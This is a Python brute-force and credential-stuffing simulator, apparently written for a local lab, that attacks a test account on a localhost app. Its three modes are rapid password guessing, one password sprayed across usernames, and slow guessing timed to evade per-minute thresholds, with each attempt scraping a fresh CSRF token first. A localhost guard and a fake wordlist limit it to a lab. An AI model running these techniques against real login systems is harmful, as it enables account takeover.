"""Brute-force / credential-stuffing attack simulator (Yousef).

Attacks ONE test account on our OWN local app. The login form is CSRF
protected, so every attempt first reads a fresh token from the login page
(worth noting in the report - a naive attacker would be blocked by CSRF).

Modes:
    fast      one IP, many passwords quickly against the victim, ends in success
    stuffing  one IP, one common password tried across many usernames
    slow      like fast but spaced out to stay under a per-minute threshold

    python bruteforce.py fast
    python bruteforce.py stuffing
    python bruteforce.py slow --delay 20

HARD RULE: only runs against localhost. Never point this at a real site.
"""
import argparse
import re
import sys
import time
from urllib.parse import urlparse

import requests

from sim_users import NORMAL_USERS, VICTIM

TARGET = "http://127.0.0.1:5000"
LOCAL_HOSTS = {"127.0.0.1", "localhost", "::1"}
CSRF_RE = re.compile(r'name="csrf_token"[^>]*value="([^"]+)"')

# Small, obviously-fake wordlist. VICTIM\'s real password is the last entry,
# so the attack burns several failed attempts before it succeeds.
WORDLIST = ["123456", "password", "qwerty", "abc123", "letmein",
            "admin", "welcome", "monkey", "dragon", "password123"]

# Fake attacker source IPs (TEST-NET documentation range).
ATTACKER_IP = {"fast": "198.51.100.66", "stuffing": "198.51.100.77", "slow": "198.51.100.88"}


def _check_local(url):
    host = urlparse(url).hostname
    if host not in LOCAL_HOSTS:
        sys.exit(f"REFUSED: {host!r} is not localhost. This tool is lab-only.")


def _csrf(session):
    r = session.get(f"{TARGET}/login", timeout=10)
    m = CSRF_RE.search(r.text)
    if not m:
        raise RuntimeError("No CSRF token on login page - is the server running?")
    return m.group(1)


def _try(session, ip, uname, password, role):
    token = _csrf(session)
    r = session.post(
        f"{TARGET}/login",
        headers={"X-Sim-IP": ip},
        data={"csrf_token": token, "uname": uname, "password": password, "role": role},
        allow_redirects=False, timeout=10,
    )
    return r.status_code == 302 and "/login" not in r.headers.get("Location", "")


def fast(delay):
    ip = ATTACKER_IP["fast"]
    print(f"[fast] {ip} -> {VICTIM['uname']}: trying {len(WORDLIST)} passwords")
    session = requests.Session()
    for i, pw in enumerate(WORDLIST, 1):
        ok = _try(session, ip, VICTIM["uname"], pw, VICTIM["role"])
        print(f"  {i:2}. {pw:12} -> {'*** SUCCESS ***' if ok else 'denied'}")
        if ok:
            print(f"Cracked after {i} attempts. Password: {pw!r}")
            return
        time.sleep(delay)
    print("Wordlist exhausted without success.")


def stuffing(delay):
    ip = ATTACKER_IP["stuffing"]
    common = "password123"
    names = [u["uname"] for u in NORMAL_USERS] + [VICTIM["uname"]]
    print(f"[stuffing] {ip} -> one password {common!r} across {len(names)} usernames")
    session = requests.Session()
    hits = 0
    for uname in names:
        role = next((u["role"] for u in NORMAL_USERS if u["uname"] == uname), VICTIM["role"])
        ok = _try(session, ip, uname, common, role)
        if ok:
            hits += 1
        print(f"  {uname:10} -> {'*** SUCCESS ***' if ok else 'denied'}")
        time.sleep(delay)
    print(f"Done. {hits} account(s) reused the common password.")


def slow(delay):
    ip = ATTACKER_IP["slow"]
    print(f"[slow] {ip} -> {VICTIM['uname']}: {delay}s between tries to stay under the threshold")
    session = requests.Session()
    for i, pw in enumerate(WORDLIST, 1):
        ok = _try(session, ip, VICTIM["uname"], pw, VICTIM["role"])
        print(f"  {i:2}. {pw:12} -> {'*** SUCCESS ***' if ok else 'denied'}  (waiting {delay}s)")
        if ok:
            print(f"Cracked after {i} slow attempts. Password: {pw!r}")
            return
        time.sleep(delay)
    print("Wordlist exhausted without success.")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(description="Brute-force attack simulator (localhost only).")
    ap.add_argument("mode", choices=["fast", "stuffing", "slow"])
    ap.add_argument("--delay", type=float, help="seconds between attempts "
                    "(default: fast 0.3, stuffing 0.3, slow 20)")
    args = ap.parse_args()
    _check_local(TARGET)
    default_delay = {"fast": 0.3, "stuffing": 0.3, "slow": 20.0}[args.mode]
    delay = args.delay if args.delay is not None else default_delay
    {"fast": fast, "stuffing": stuffing, "slow": slow}[args.mode](delay)
